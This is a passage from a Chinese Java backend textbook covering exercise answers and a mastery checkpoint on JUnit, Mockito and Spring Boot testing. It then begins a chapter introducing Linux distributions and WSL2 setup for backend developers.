预防：团队约定所有数据层测试都显式写 `Replace.NONE` ，使用哪个数据库由配置决定，而不是由一个隐含的 默认值决定。附录 D 的实测表明，Spring Boot 4 把默认值改成了 `NON_TEST` （由 `@ServiceConnection` 等方 式提供的测试数据源不再被替换），但普通配置的 H2 数据源仍会被替换，升级时要重新检查这类测试。 **练习 49-15 解答**　`securityFilterChain` 的参数 2 是 `RestAuthenticationEntryPoint` ，它是 `@Component` ， `@WebMvcTest` 不扫描它。只补上入口点，笔者看到的下一个报错是 `Parameter 0 of constructor in` `...RestAuthenticationEntryPoint required a bean of type ...ErrorResponseWriter` ，再往后还有参数 3 `RestAccessDeniedHandler` 。正确写法是 `@Import({SecurityConfig.class,`

`RestAuthenticationEntryPoint.class, RestAccessDeniedHandler.class, ErrorResponseWriter.class})` 。判 断规则：缺少的 Bean 如果属于**被测范围本身**（Web 层与安全层的组件，它们的真实行为决定了 401/403 的 响应），用 `@Import` 引入真实对象；如果属于**下层或外部**（Service、Mapper、 `JwtService` 这类需要配置 或资源的组件），用 `@MockitoBean` 替换。用替身代替入口点，401 的响应体就成了替身的默认行为，测试也 就失去了意义。

**练习 49-16 解答**　测试类上的 `@Transactional` 让测试方法运行在一个测试事务中；MockMvc 在同一线程 中调用 `OrderService.createOrder` ，它的 `@Transactional` （传播行为 REQUIRED）**加入**了这个测试事务， 而不是自己开启并提交一个新事务。测试事务直到测试结束才回滚，从未提交，

`@TransactionalEventListener(phase = AFTER_COMMIT)` 的监听器永远不会执行，通知自然没有发送。这正是 第 39 章所说的“测试事务改变了被测代码的事务边界”。

修复有两种：一是去掉 `@Transactional` ，改用 `@Sql` 在每个测试前重置数据，让被测方法自己开启、提交事 务（推荐， `OrderFlowIT` 就是这样做的）；二是在测试中显式提交，笔者验证过加上下面两行之后测试通 过：

**Java**

` TestTransaction.flagForCommit();       `` //  `_提交测试事务，触发_`  AFTER_COMMIT  `_监听器_ `TestTransaction.end();`

第二种做法会把数据真的写进数据库，后续测试需要自己清理，只适合偶尔使用。

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

**练习 49-17 解答**　按 49.13.1 节设置 TEST\_DB\_URL 等三个变量后运行 mvn verify ，笔者的结果是 46 个 \*Test 与 2 个 \*IT 全部通过（容器测试在没有 Docker 时跳过），与 H2 完全一致，说明本章的 SQL 没有 用到两者有差异的特性。一个“H2 上失败、MySQL 上通过”的例子就是 ProductSearchContainerIT 中的断 言： searchByName("java") 在 MySQL 上返回“Java 编程入门”，在 H2 上返回空列表。这样的测试应该放 进容器测试（命名为 \*IT ，由 mvn verify 运行），而不是普通的 H2 Mapper 测试——放在 H2 上它会失 败，于是有人会“修改断言让它在 H2 上通过”，测试就失去了意义。CI 中要提供 Docker，并把测试报告中 Skipped 的数量作为检查项，防止它被 disabledWithoutDocker 悄悄跳过。

**练习 49-18 解答**　在 application-test.yml 的 logging.level 中加入 org.springframework.test.context.cache: debug ，配套工程的 mvn test 最后一条统计为 size = 3 ... missCount = 3 。组合注解的写法如下。笔者用它替换 OrderControllerTest 的三个注解后，10 个测试照常 通过；另一个同样使用 @MiniMallWebMvcTest(OrderController.class) 、替身集合也相同的测试类直接复用 了它的上下文（0.09 秒），而 controllers 换成另一个 Controller 的测试类则启动了新的上下文：

**Java**

@Target(ElementType.TYPE) @Retention(RetentionPolicy.RUNTIME)

@WebMvcTest @Import({SecurityConfig.class, RestAuthenticationEntryPoint.class,

 RestAccessDeniedHandler.class, ErrorResponseWriter.class}) @ActiveProfiles("test")

public @interface MiniMallWebMvcTest { @AliasFor(annotation = WebMvcTest.class, attribute = "controllers")

 Class\<?\>\[\] value() default {}; }

用法是 @MiniMallWebMvcTest(OrderController.class) 。好处有两点：可维护性——安全配置新增一个组件 时只改一处，不会出现“某个测试类忘了导入、测的是默认规则”的情况；缓存——所有 Web 切片的导入和 profile 完全一致，只要 @MockitoBean 的集合也一致（同样可以收敛到一个基类中），它们就共用一个上下 文。上面的实验说明 controllers 不同也会形成不同的上下文；Controller 数量不多时，不指定 controllers 、让所有 Web 切片加载全部 Controller 并共用同一组替身，整体反而更快。

## Java 后端开发完整自学教材 · 第四卷 Phase 7 阶段验收：测试（Testing）

# Phase 7 阶段验收：测试（Testing）

**阶段验收** **验收原则**

本阶段要证明你能为业务代码设计有价值的测试用例，并按测试金字塔写出稳定、快速、互不依赖的单 元测试、切片测试与集成测试，让测试真正保护重构；通过标准是标为 MUST 的能力全部有证据，3 个 实操任务均达到 70 分且没有触发否决项。

## 能力清单

我能说出单元、集成、端到端测试的区别与测试金字塔，并为一个功能决定各层写什么测试。

**MUST KNOW**

我能用 AAA 结构和清晰的命名写出符合 FIRST 原则的测试。 **MUST KNOW**

我能熟练使用 `assertEquals` 、 `assertThrows` （并检查消息）、 `assertAll` 与 AssertJ，并正确比较 `BigDecimal` 。 **MUST KNOW**

我能用等价类与边界值设计用例，并用 `@ParameterizedTest` 配合 `@CsvSource` 、 `@MethodSource` 覆盖。

**MUST KNOW**

我能避免测试之间共享状态，并通过注入 `Clock` 让时间相关的测试稳定。 **MUST KNOW**

我能用 `@Mock` 、 `@InjectMocks` 、 `when/thenReturn` 、 `verify` 与 `ArgumentCaptor` 测试 Service。

**MUST KNOW**

我能判断哪些依赖该 mock、哪些不该 mock，并识别 over-mocking。 **MUST KNOW**

我能用 `@WebMvcTest` + MockMvc + `@MockitoBean` 断言状态码、JSON 字段、校验错误与异常响应。

**MUST KNOW**

我能在测试中处理 Spring Security（ `@WithMockUser` 、断言 401 与 403），并解决切片测试中自定义 Filter 依赖缺失的问题。 **MUST KNOW**

我能用 `@MybatisTest` 或 `@SpringBootTest` + H2 测试 Mapper，并说出 H2 与 MySQL 方言差异的风 险。 **MUST KNOW**

我能用 `mvn test` 运行全部或单个测试类，读懂 surefire 报告并定位失败原因。 **MUST KNOW**

我能在测试保护下重构代码，用测试证明行为不变。 **MUST KNOW**

我能用 Testcontainers + `@ServiceConnection` 编写需要真实 MySQL 的集成测试。 **SHOULD KNOW**

我能用 JaCoCo 生成覆盖率报告，并解释为什么不追求 100%。 **SHOULD KNOW**

## 实操验收任务

**重要说明** **验收规则**

**闭卷**：可以查 JUnit 5、Mockito、AssertJ 与 Spring Boot Testing 的官方文档，不能翻看本书正 文、复制以前的测试或让 AI 生成代码。

Java 后端开发完整自学教材 · 第四卷 Phase 7 阶段验收：测试（Testing）

- **计时**：限时内完成且得分 ≥ 70 为“通过”；超时不超过一半且得分 ≥ 70 为“合格待复测”，一周 后换题重做；其余为“未通过”。
- **否决项**：出现任意一项即判为未通过。保存测试代码与 `mvn test` 的真实输出。

### 任务 1　优惠券计算器测试套件（限时 60 分钟）

### 规格： `CouponCalculator(Clock clock)` 提供 `BigDecimal payable(BigDecimal orderAmount, Coupon`

`coupon)` ，其中 `Coupon(String code, CouponType type, BigDecimal threshold, BigDecimal value,` `BigDecimal maxDiscount, Instant expiresAt)` 。满减券（THRESHOLD）在订单金额达到门槛（含等于）时 减去 `value` ；折扣券（DISCOUNT）按 `value` 打折（ `value` 是折扣率，0.85 表示 85 折，优惠额为订单金 额 ×（1 − `value` ）），优惠额最多为 `maxDiscount` （为 null 表示不封顶）；无门槛券 （NO\_THRESHOLD）直接减去 `value` 。中间计算不舍入，只对最终的应付金额保留 2 位小数并使用 HALF\_UP，结果最低 0.01 元；当前时间不早于 `expiresAt` 时抛 `CouponExpiredException` ；订单金额不大于 0 时抛 `IllegalArgumentException` ，消息为“订单金额必须大于 0”。

### 先实现，再写测试；至少覆盖下面 8 个用例，并用 JaCoCo 证明行覆盖率不低于 90%。

| **编号** | **场景** | **期望结果** |
| ---: | --- | ---: |
| 1 | 满 100 减 20，订单 100.00 | 80.00 |
| 2 | 满 100 减 20，订单 99.99 | 99.99 |
| 3 | 85 折，订单 100.00 | 85.00 |
| 4 | 85 折且最多优惠 10，订单 100.00 | 90.00 |
| 5 | 85 折，订单 10.10 | 8.59（若用 HALF\_EVEN，或先把优惠额舍入再相减，会得到 8.58） |
| 6 | 无门槛减 10，订单 5.00 | 0.01 |
| 7 | 当前时间正好等于 `expiresAt` | 抛 `CouponExpiredException` |
| 8 | 订单金额为 0 或 -1 | 抛 `IllegalArgumentException` 且消息正确 |

### 评分要点（满分 100）：8 个用例各 5 分，共 40 分；参数化与边界值 15 分；时间可控（固定 `Clock` ）10

### 分；断言质量 15 分（金额的比较方式正确： `isEqualByComparingTo` 、 `compareTo` ，或写全两位小数的期望 值；异常检查消息）；结构与命名 10 分；覆盖率 10 分。否决项：测试依赖真实的当前时间；测试之间存在 执行顺序依赖。

### 任务 2　订单模块测试金字塔（限时 90 分钟）

### 基于 Phase 5 完成的订单模块编写：

1. `OrderServiceTest` （Mockito）：下单成功时用 `ArgumentCaptor` 校验保存的金额与明细；库存不足时验 证 `orderMapper.insert` 从未被调用；商品已下架；取消非待支付订单。
2. `OrderControllerTest` （ `@WebMvcTest` + `@MockitoBean` ）：201 + Location； `items` 为空时返回 400， 且 `errors` 中有 `field` 为 `items` 的条目（用 JsonPath 过滤表达式 `$.errors[?(@.field == 'items')]` 断言，不依赖下标）；订单不存在返回 404 与 `ORDER_NOT_FOUND` ；未登录返回 401；普通用户调用退款接 口 `POST /api/admin/orders/{id}/refund` 返回 403。
3. `OrderMapperTest` （ `@MybatisTest` + H2）：插入后 `findDetailById` 返回订单与 2 条明细。

Java 后端开发完整自学教材 · 第四卷 Phase 7 阶段验收：测试（Testing）

4. 一个 @SpringBootTest 集成测试：第 2 个商品库存不足时整体回滚。

### 验收标准： mvn test 全部通过且总耗时少于 60 秒；没有 Thread.sleep ；为各测试类加上

### @TestMethodOrder(MethodOrderer.Random.class) 后仍全部通过；测试不访问外部网络。

### 评分要点（满分 100）：Service 单元测试 30 分；Controller 切片测试 25 分；Mapper 测试 15 分；集成

### 测试 15 分；稳定性与速度 15 分。否决项：测试连接真实的共享数据库。

## 任务 3　修复不可靠的测试（限时 30 分钟）

### 项目使用 spring-boot-starter-test ，另有一个旧依赖顺带引入了 JUnit 4 的 jar。下面的测试类在本地 mvn test 输出 Tests run: 0, Failures: 0, Errors: 0, Skipped: 0 与 BUILD SUCCESS 。找出其中 4 个问题，逐 一修复并说明每个问题的危害。

**CouponCalculatorTests.java** **Java**

import org.junit.Test;

import java.math.BigDecimal; import java.time.Clock;

import java.time.Instant; import java.util.ArrayList;

import java.util.List;

import static org.junit.jupiter.api.Assertions.assertEquals;

public class CouponCalculatorTests { private static final List\<String\> usedCodes = new ArrayList\<\>();

 private final CouponCalculator calculator = new CouponCalculator(Clock.systemUTC());

 @Test public void fullReduction() {

 Coupon coupon = new Coupon("FULL100", CouponType.THRESHOLD, new BigDecimal("100"), new BigDecimal("20"), null, Instant.now().plusSeconds(1)); BigDecimal result = calculator.payable(new BigDecimal("100.00"), coupon); assertEquals(new BigDecimal("80"), result);

 usedCodes.add(coupon.code()); }

 @Test public void onlyOneCouponUsed() {

 assertEquals(1, usedCodes.size()); }

}

### 评分要点（满分 100）：每找到并修复一个问题 20 分，共 80 分；危害说明 20 分。否决项：用 @Disabled 跳过失败的测试。

# 概念自测

1. 单元测试与集成测试有什么区别？测试金字塔为什么是“金字塔”形状？
2. FIRST 原则指什么？
3. 默认情况下， @BeforeAll 方法为什么必须是 static？
4. 如何断言一个方法抛出了异常，并检查异常消息？

Java 后端开发完整自学教材 · 第四卷 Phase 7 阶段验收：测试（Testing）

5. 比较 BigDecimal 结果时，直接用 assertEquals 有什么陷阱？推荐怎样写？
6. 如何让依赖当前时间的代码变得可测试？
7. Mock 与 Stub 有什么区别？
8. @Mock 与 @InjectMocks 分别做什么？没有 MockitoExtension 时会怎样？
9. 哪些东西不应该被 mock？over-mocking 有什么危害？

10. @SpringBootTest 与 @WebMvcTest 有什么区别？各适合测什么？
11. @MockitoBean 与 @MockBean 是什么关系？
12. Mapper 测试在 H2 上通过，能说明 SQL 在 MySQL 上一定正确吗？
13. 行覆盖率达到 100% 是否意味着没有 bug？

# 调试自测

### 每题先写出排查思路（可能原因 → 验证方法 → 根本原因 → 修复），再对照参考答案。

## 调试自测 1　Service 单元测试一运行就 NPE

### 测试类中声明了 @Mock ProductMapper 、 @Mock OrderMapper 与 @InjectMocks OrderService orderService ，运行结果：

java.lang.NullPointerException: Cannot invoke "com.example.minimall.service.OrderService.createOrder(java.lang.Long, int)" because "this.orderService" is null

## 调试自测 2　库存不足的测试报 UnnecessaryStubbingException

**Java**

@Test void should\_throw\_when\_stock\_insufficient() {

 when(productMapper.decreaseStock(1001L, 5)).thenReturn(0); when(orderMapper.insert(anyString())).thenReturn(1);

 assertThatThrownBy(() -\> orderService.createOrder(1001L, 5)) .isInstanceOf(IllegalStateException.class);

}

org.mockito.exceptions.misusing.UnnecessaryStubbingException: Unnecessary stubbings detected.

Clean & maintainable test code requires zero unnecessary code. Following stubbings are unnecessary (click to navigate to relevant line of code): 1. -\> at 

com.example.minimall.service.OrderServiceStrictTest.should\_throw\_when\_stock\_insufficient(OrderServiceStrict Test.java:27)

Please remove unnecessary stubbings or use 'lenient' strictness. More info: javadoc for UnnecessaryStubbingException class.

Java 后端开发完整自学教材 · 第四卷 Phase 7 阶段验收：测试（Testing）

### 调试自测 3　`@WebMvcTest(ProductController.class)` 启动失败

```
***************************APPLICATION FAILED TO START
***************************
Description:
Parameter 0 of constructor in com.example.minimall.security.JwtAuthenticationFilter required a bean of type 'com.example.minimall.security.JwtService' that could not be found.
Action:
Consider defining a bean of type 'com.example.minimall.security.JwtService' in your configuration.
```

## 自评量表

| **能力维度** | **入门（1 分）** | **合格（2 分）** | **熟练（3 分）** |
| --- | --- | --- | --- |
| 测试设计 | 只测“正常情况” | 能用等价类与边界值设计用例 | 能按测试金字塔规划整个模块的测试 |
| JUnit 5 | 会写 `@Test` 与`assertEquals` | 能用参数化测试、生命周期与异常断言 | 能写出稳定、可读、互不依赖的测试套件 |
| Mockito | 会 `mock` 与 `when` | 能用 `verify` 、 `ArgumentCaptor` 测试协作 | 能判断 mock 的边界，避免 over-mocking |
| Spring Boot 测试 | 只会 `@SpringBootTest` | 能用 `@WebMvcTest` 、 `@MybatisTest`与安全测试 | 能快速解决切片测试的上下文问题 |
| 工程化 | 在 IDE 中点运行 | 能用 Maven 运行测试并读懂报告 | 能用覆盖率与 Testcontainers 提升可信度 |

### 打分方法：每个维度记 1～3 分，“合格”和“熟练”必须有证据；5 个维度都不低于 2 分即达到本阶段要 求。

## 未通过怎么办

| **常见短板** | **回到哪里** | **补救练习** |
| --- | --- | --- |
| 用例设计只覆盖正常路径 | 第 48 章 48.11 | 为任务 1 每条规则写出等价类与边界值清单 |
| 测试不稳定 | 第 48 章 48.3、48.6；第 48 章调试训练 | 引入 `Clock` 并随机执行顺序，连续运行 20 次 |
| Mockito 用法出错 | 第 49 章 49.3–49.6 | 重写 `OrderServiceTest` ，每个测试只 stub 真正用到的调用 |
| 不知道该 mock 什么 | 第 49 章 49.7 | 把一个 over-mocking 的测试改写为使用真实值对象的测试 |

Java 后端开发完整自学教材 · 第四卷 Phase 7 阶段验收：测试（Testing）

| **常见短板** | **回到哪里** | **补救练习** |
| --- | --- | --- |
| 切片测试起不来 | 第 49 章 49.9–49.12 | 为带 JWT 过滤器的 Controller 写出能启动的`@WebMvcTest` |
| 数据层测试缺失 | 第 49 章 49.13、49.14 | 为每个 Mapper 方法写测试，用 `@Sql` 准备数据 |

## 进入下一阶段的条件

1. 能力清单中 12 条 MUST 全部打勾，且每条都有证据。
2. 3 个实操任务均为“通过”，或“合格待复测”且已完成复测。
3. 概念自测 13 题至少答对 11 题，答错的题回到对应章节重学后重答。
4. 调试自测 3 题都能写出完整的排查思路，自评量表中没有 1 分的维度。

**知识连接** **与 Phase 8 的知识连接**

- `mvn test` 与 surefire 报告 → 第 53 章 CI 在每次提交时执行 `mvn -B verify` ，测试失败即阻止合 并。
- JaCoCo 覆盖率 → 第 53 章 53.10 质量门禁。
- Testcontainers → 第 53 章 53.6 在 GitHub Actions 的 Ubuntu runner 上运行依赖 Docker 的测 试。

**Phase 7 测试** 自动运行 **Phase 8 运维与部署** 工程进阶 **Phase 9 进阶后端**

单元、切片、集成测试 Linux、Docker、部署、CI/CD、监控 代码质量、模式、性能、系统设计

## 参考答案

### 概念自测答案

1. 单元测试隔离依赖、只验证一个类或方法的逻辑，快而稳定；集成测试验证多个组件或真实中间件的协 作，更可信但更慢、更脆弱。越往上的测试成本越高、数量应越少，所以底层的单元测试最多。
2. Fast（快）、Independent（相互独立）、Repeatable（任何环境可重复）、Self-validating（自动判断 通过与否）、Timely（及时编写）。
3. JUnit 5 默认为每个测试方法创建一个新的测试类实例，而 `@BeforeAll` 在所有测试之前只执行一次，此 时还没有实例，所以必须是 static；使用 `@TestInstance(Lifecycle.PER_CLASS)` 时可以不是。
4. 用 `assertThrows` 取得异常对象，再断言其消息；或用 AssertJ 的 `assertThatThrownBy(...).isInstanceOf(...).hasMessage(...)` 。
5. `assertEquals` 调用的是 `BigDecimal.equals` ，它同时比较数值和精度（scale）， `80` 与 `80.00` 不相等，

期望值随手写成 `new BigDecimal("80")` 就会失败。只关心数值时用 `assertThat(result).isEqualByComparingTo("80")` ，或断言 `compareTo` 的结果为 0；精度本身是契约 （例如必须两位小数）时，把期望值写全： `assertEquals(new BigDecimal("80.00"), result)` 或 `assertThat(result).isEqualTo("80.00")` 。

6. 不在业务代码中直接调用 `Instant.now()` ，而是注入 `Clock` ；测试中用 `Clock.fixed(...)` 固定时间。

Java 后端开发完整自学教材 · 第四卷 Phase 7 阶段验收：测试（Testing）

7. Stub 只提供预设的返回值，让被测代码能运行下去；Mock 还会记录交互，供测试验证“是否以正确参数 调用了某个依赖”。
8. `@Mock` 创建依赖的模拟对象； `@InjectMocks` 创建被测对象，并优先通过构造器注入这些 mock。没有 `@ExtendWith(MockitoExtension.class)` （或手动初始化）时，注解不会被处理，字段都是 null。
9. 不要 mock 值对象、DTO、record、被测类本身和简单的纯函数；对于不属于自己的复杂类型，优先自己

封装接口再 mock。over-mocking 让测试与实现细节耦合：一重构测试就失败，而且测的是 mock 的行 为而不是真实代码。

10. `@SpringBootTest` 加载完整上下文，适合端到端的集成测试； `@WebMvcTest` 只加载 MVC 相关的 Bean， 适合测试 Controller 的参数绑定、校验、状态码与 JSON，其依赖用 `@MockitoBean` 替换，启动快得多。
11. `@MockitoBean` 是 Spring Framework 6.2 提供的新注解，用于在测试上下文中用 mock 替换 Bean； `@MockBean` 自 Spring Boot 3.4 起被弃用，Spring Boot 4 中已移除。
12. 不能。H2 的 MySQL 兼容模式并不完整，函数、 `ON DUPLICATE KEY UPDATE` 、锁行为、排序规则等都可能

不同。关键 SQL 应在 Testcontainers 的真实 MySQL 上验证。

13. 不是。覆盖率只说明代码被执行过，不说明断言是否正确、边界是否覆盖。应关注关键业务分支与风险 点，而不是盲目追求数字。

### 调试自测答案

**调试自测 1**

**可能原因（Possible Causes）**：测试类缺少 `@ExtendWith(MockitoExtension.class)` ，Mockito 的注解没有

被处理。

**排查过程（Investigation）**：消息指出 `this.orderService` 为 null，说明 `@InjectMocks` 根本没有生效；查 看类上的注解，确实没有扩展声明。

**根本原因（Root Cause）**： `@Mock` 与 `@InjectMocks` 只是标记，需要 `MockitoExtension` （或 `MockitoAnnotations.openMocks(this)` ）在每个测试前创建对象并注入。

**修复（Fix）**：在测试类上加 `@ExtendWith(MockitoExtension.class)` 。

**预防（Prevention）**：用 IDE 的测试模板统一生成测试类；第一次运行就失败的测试先检查初始化，而不是 业务逻辑。

**调试自测 2**

**可能原因（Possible Causes）**：库存不足时 `createOrder` 提前抛出异常， `orderMapper.insert` 根本不会被 调用，对它的 stub 是多余的。

**排查过程（Investigation）**：报告指出第 27 行的 stub 没有被使用，正是 `orderMapper.insert` 。

**根本原因（Root Cause）**： `MockitoExtension` 默认使用严格桩（strict stubs），未被使用的 stub 会让测 试失败，提醒你测试代码与真实执行路径不符。

**修复（Fix）**：删除这条 stub，并补充 `verify(orderMapper, never()).insert(anyString());` ，明确表达

“库存不足时不应创建订单”。

**预防（Prevention）**：每个测试只 stub 本路径真正用到的调用；不要用 `lenient()` 掩盖问题。

Java 后端开发完整自学教材 · 第四卷 Phase 7 阶段验收：测试（Testing）

**调试自测 3** **可能原因（Possible Causes）**： `JwtAuthenticationFilter` 被写成了 `@Component` 。 `@WebMvcTest` 会扫描 `Filter` 类型的 Bean，于是它被加载了，但它依赖的 `JwtService` 是普通的 `@Service` ，不在切片范围内。 **排查过程（Investigation）**：报告指出是 `JwtAuthenticationFilter` 的构造器参数缺少 `JwtService` ，而被 测的 `ProductController` 本身并不依赖它；打开过滤器类，类上标注了 `@Component` 。 **根本原因（Root Cause）**：切片测试只加载 MVC 相关的组件，过滤器成了 Bean 就成了切片的一部分，它 的依赖却不是，必须由测试显式提供。

**修复（Fix）**：首选第 41 章的写法：过滤器不注册为 Bean，在 `SecurityConfig` 中 `new` 出来；切片测试用 `@Import` 导入 `SecurityConfig` 与入口点、处理器等 Web 层组件，再用 `@MockitoBean JwtService` `jwtService;` 替换下层依赖。暂时不能改生产代码时，在测试中补上 `@MockitoBean JwtService` ，依赖链上缺 少的其他 Bean（例如过滤器若还依赖 `RestAuthenticationEntryPoint` ）会依次报出，Web 层组件用 `@Import` 、下层依赖用 `@MockitoBean` 补齐。

**预防（Prevention）**：为切片测试准备一套共用的测试配置；新增 Filter 时同步检查相关的切片测试能否启 动。

Java 后端开发完整自学教材 · 第四卷 Phase 8 · 运维与部署

# PHASE 8

# Phase 8　运维与部署

### _DevOps & Deployment_

掌握 Linux、Docker 与 Docker Compose，把应用部署到服务器，用 Nginx 反向代理，用 GitHub Actions

| 自动化，并通过监控知道系统是否健康。 |  |
| --- | --- |
| **第 50 章** | Linux 基础与服务器操作 |
| **第 51 章** | Docker 与 Docker Compose |
| **第 52 章** | 部署上线：从 JAR 到生产环境 |
| **第 53 章** | CI/CD 与 GitHub Actions |
| **第 54 章** | 监控与可观测性：Actuator、Metrics 与日志 |
| **验收** | Phase 8 阶段验收（Mastery Checkpoint） |

## Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

**PHASE 8 · DEVOPS & DEPLOYMENT · 运维与部署**

**第 50 章**

# Linux 基础与服务器操作

_Chapter 50 · Linux for Backend Developers_

**本章学习目标**

- 解释后端为什么离不开 Linux，比较 Ubuntu、Debian、Rocky/AlmaLinux、Alpine 的定位，并在 Windows 上用 WSL2、虚拟机或云服务器得到一台可用的 Linux。
- 熟练使用文件、目录与查看命令，能用 `grep` 、 `find` 、管道、重定向和 `awk` / `sed` / `sort` / `uniq` 从真 实日志中找出错误、统计接口访问量、按时间范围截取日志。
- 读懂 `rwx` 权限位，正确使用 `chmod` 、 `chown` 、 `sudo` ，并说明为什么应用必须用专用的普通用户运 行。
- 用 `ps` 、 `top` 、 `jps` 、 `kill` 管理进程，说清 `kill -15` 与 `kill -9` 的区别；用 `ss` 、 `lsof` 、 `curl` 、 `nc` 判断网络问题出在哪一层。
- 编写 systemd 单元文件托管 Spring Boot 应用，用 `systemctl` 与 `journalctl` 启停服务、查看状 态和日志，并逐行解释 `minimall.service` 。
- 用 SSH 密钥登录服务器，用 `scp` / `rsync` 上传 jar，编写带健康检查与自动回滚的部署脚本，用 cron 安排定时任务。
- 按固定流程排查应用启动失败：端口占用、Java 版本不对、配置错误、权限不足、内存不足、数据 库连不上。

**知识连接** **本章在路线图中的位置**

- **前置知识**：第 2 章（IP 与端口、 `0.0.0.0` 与 `127.0.0.1` 、curl 与 nc、安全组与防火墙）；第 3 章 （终端与 Shell、绝对路径与相对路径、环境变量与 PATH、在 Linux 上安装 JDK）；第 15 章 （ `jps` 、 `jcmd` 、 `jstack` 与 OOM）；第 30 章（可执行 jar、 `java -jar` 、外部化配置与 profile、 读懂启动日志）；第 36 章（日志级别与日志文件）。
- **本章解决的问题**：jar 打好之后，怎样把它放到一台没有图形界面的 Linux 服务器上可靠地运行；出 了问题时，怎样在命令行里查日志、查进程、查端口，找到原因。
- **后续应用**：第 51 章的容器本质上是一个精简的 Linux， `docker exec` 进去以后用的全是本章命令； 第 52 章在本章的 systemd 托管之上加 Nginx、HTTPS 与上线检查；第 53 章的流水线通过 SSH 执行本章的部署脚本；第 54 章的健康检查与监控、第 59 章的线上排查都建立在本章的命令习惯之 上。

| Java 后端开发完整自学教材 · 第四卷 |  | 第 50 章 Linux 基础与服务器操作 |
| --- | --- | --- |
| **50.1 为什么后端必须会 Linux；常见发行版**  | **MUST KNOW** |  |
| **50.1.1 你的代码最终跑在 Linux 上 MUST KNOW** | **50.1.1 你的代码最终跑在 Linux 上 MUST KNOW** | **50.1.1 你的代码最终跑在 Linux 上 MUST KNOW** |

打开任何一家互联网公司的生产环境，几乎所有后端服务都运行在 Linux 上：云服务器的默认镜像是 Linux， 第 51 章的 Docker 容器是 Linux 进程，Kubernetes 集群的节点也是 Linux。原因很实际：免费开源；稳 定，一台服务器可以连续运行几个月不重启；没有图形界面，内存和 CPU 都留给应用；所有操作都能用命令 完成，适合远程管理和自动化；MySQL、Redis、Nginx、RabbitMQ 这些服务端软件首先为 Linux 设计。 对 Java 后端来说，“会 Linux”不是要成为系统管理员，而是能独立完成下面这些每天都会发生的事：

| **场景** | **用到的命令** | **本章位置** |
| --- | --- | --- |
| 把新版本 jar 放到服务器并启动 | `scp` 、 `java -jar` 、 `systemctl` | 50.14、50.17 |
| 接口报 500，看日志里写了什么 | `tail -f` 、 `grep` 、 `less` 、 `journalctl` | 50.6、50.7、50.12 |
| 服务“挂了”，确认进程还在不在 | `ps` 、 `jps` 、 `systemctl status` | 50.10、50.12 |
| 启动报端口被占用，找出是谁占的 | `ss -tlnp` 、 `lsof` | 50.11 |
| 磁盘满了、内存不够了 | `df` 、 `du` 、 `free` 、 `top` | 50.15、50.10 |
| 每天凌晨备份、清理旧日志 | `tar` 、 `find` 、 `cron` | 50.15、50.16 |

**通俗理解** **服务器是一间只能打电话进去的机房** 你的笔记本像自己的书房，有显示器、有鼠标，做什么都看得见。服务器则像远处一间没有窗户、没有 显示器的机房，你只能通过一根电话线（SSH）给里面的值班员下指令，他用文字回复你。命令行就是 你们的通话语言：说得准确，他能替你部署、查账、修故障；说错一个字（比如删除时多打了一个空 格），他也会一丝不苟地照做。

### 50.1.2 发行版：同一个内核，不同的“整机方案” MUST KNOW

严格地说，Linux 只是**内核（Kernel）**：它管理 CPU、内存、磁盘和网络，并为程序提供系统调用。平时说 的“装一个 Linux”，装的是**发行版（Distribution）**：内核加上 Shell、常用工具（ `ls` 、 `grep` ……）、**软件** **包管理器（Package Manager）** 和默认配置，由某个社区或公司打包并负责安全更新。各发行版的命令绝 大部分相同，差别主要在包管理器和默认配置上。

| **发行版** | **包管理器** | **特点** | **常见场景** |
| --- | --- | --- | --- |
| Ubuntu Server 24.04LTS | `apt` | 资料最多；LTS 版提供 5 年标准安全更新 | 学习、云服务器默认镜像 |
| Debian 13 | `apt` | 稳定保守，是 Ubuntu 的上游 | 服务器、很多 Docker 基础镜像 |
| Rocky Linux /AlmaLinux | `dnf` | 与红帽企业版 RHEL 二进制兼容，CentOS 停止维护后的主要替代 | 传统企业、金融、运营商 |
| Alpine Linux | `apk` | 镜像只有几 MB，用 musl libc 代替 glibc | 追求极小体积的容器镜像 |

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

怎么选：学习和个人服务器选 **Ubuntu 24.04 LTS**，本章所有命令以它为准；公司用 RHEL 系就跟着公司 走，差别主要在 `dnf` 与 `firewalld` ，50.11 和 50.13 节给出对照；容器镜像留到第 51 章讨论（本书使用的 `eclipse-temurin:21-jre` 镜像基于 Ubuntu）。想确认一台机器装的是什么发行版，读 `/etc/os-release` ：

**Shell**

```
grep -E '^(NAME|VERSION_ID|VERSION_CODENAME|ID_LIKE)=' /etc/os-release
```

示例输出（Ubuntu 24.04）：

```
NAME="Ubuntu"
VERSION_ID="24.04"
VERSION_CODENAME=nobleID_LIKE=debian
```

`ID_LIKE=debian` 说明它属于 Debian 家族，网上查到的 Debian 资料基本都能用； `noble` 是 24.04 的代号， 添加第三方软件源时经常要填它。

**开发者思维** **为什么生产服务器不追求“最小”的 Alpine？** Alpine 小，是因为它用 musl libc 和 BusyBox 代替了 glibc 和 GNU 工具。代价是：依赖本地库 （native library）的组件可能出现兼容问题，BusyBox 版的 `ps` 、 `grep` 支持的参数更少，排查问题时 常常缺工具。服务器的磁盘不差那几百 MB，**稳定、好排查比体积更重要**。体积真正敏感的是需要频繁 拉取的容器镜像；即便如此，第 51 章选用的也是基于 Ubuntu 的 `eclipse-temurin:21-jre` ，要换成 Alpine 这类极小镜像，得先确认所有依赖都兼容 musl。

### 50.2 获得 Linux 环境 MUST KNOW

### 50.2.1 三种方式怎么选 MUST KNOW

| **方式** | **优点** | **缺点** | **适合** |
| --- | --- | --- | --- |
| WSL2 | 与 Windows 无缝集成，几秒启动，占用小 | 网络默认是 NAT，和真实服务器略有差异 | 日常学习，本章全部练习 |
| 虚拟机 | 一台完整的“服务器”，可以快照、随便折腾 | 占内存（建议 2 GB 以上），安装稍麻烦 | 模拟真实部署与网络实验 |
| 云服务器 | 真实的公网环境 | 要花钱；暴露在公网，安全要自己负责 | 第 52 章正式上线 |

**WSL2（Windows Subsystem for Linux 2）** 是 Windows 内置的功能：它在一个轻量虚拟机里运行真正 的 Linux 内核，你可以像打开一个终端窗口一样打开 Ubuntu。

### 50.2.2 在 Windows 上安装 WSL2 MUST KNOW

前提是 Windows 10 2004 及以上或 Windows 11，并且 BIOS 中开启了虚拟化（任务管理器 → 性能 → CPU，看“虚拟化：已启用”）。以**管理员身份**打开 PowerShell：

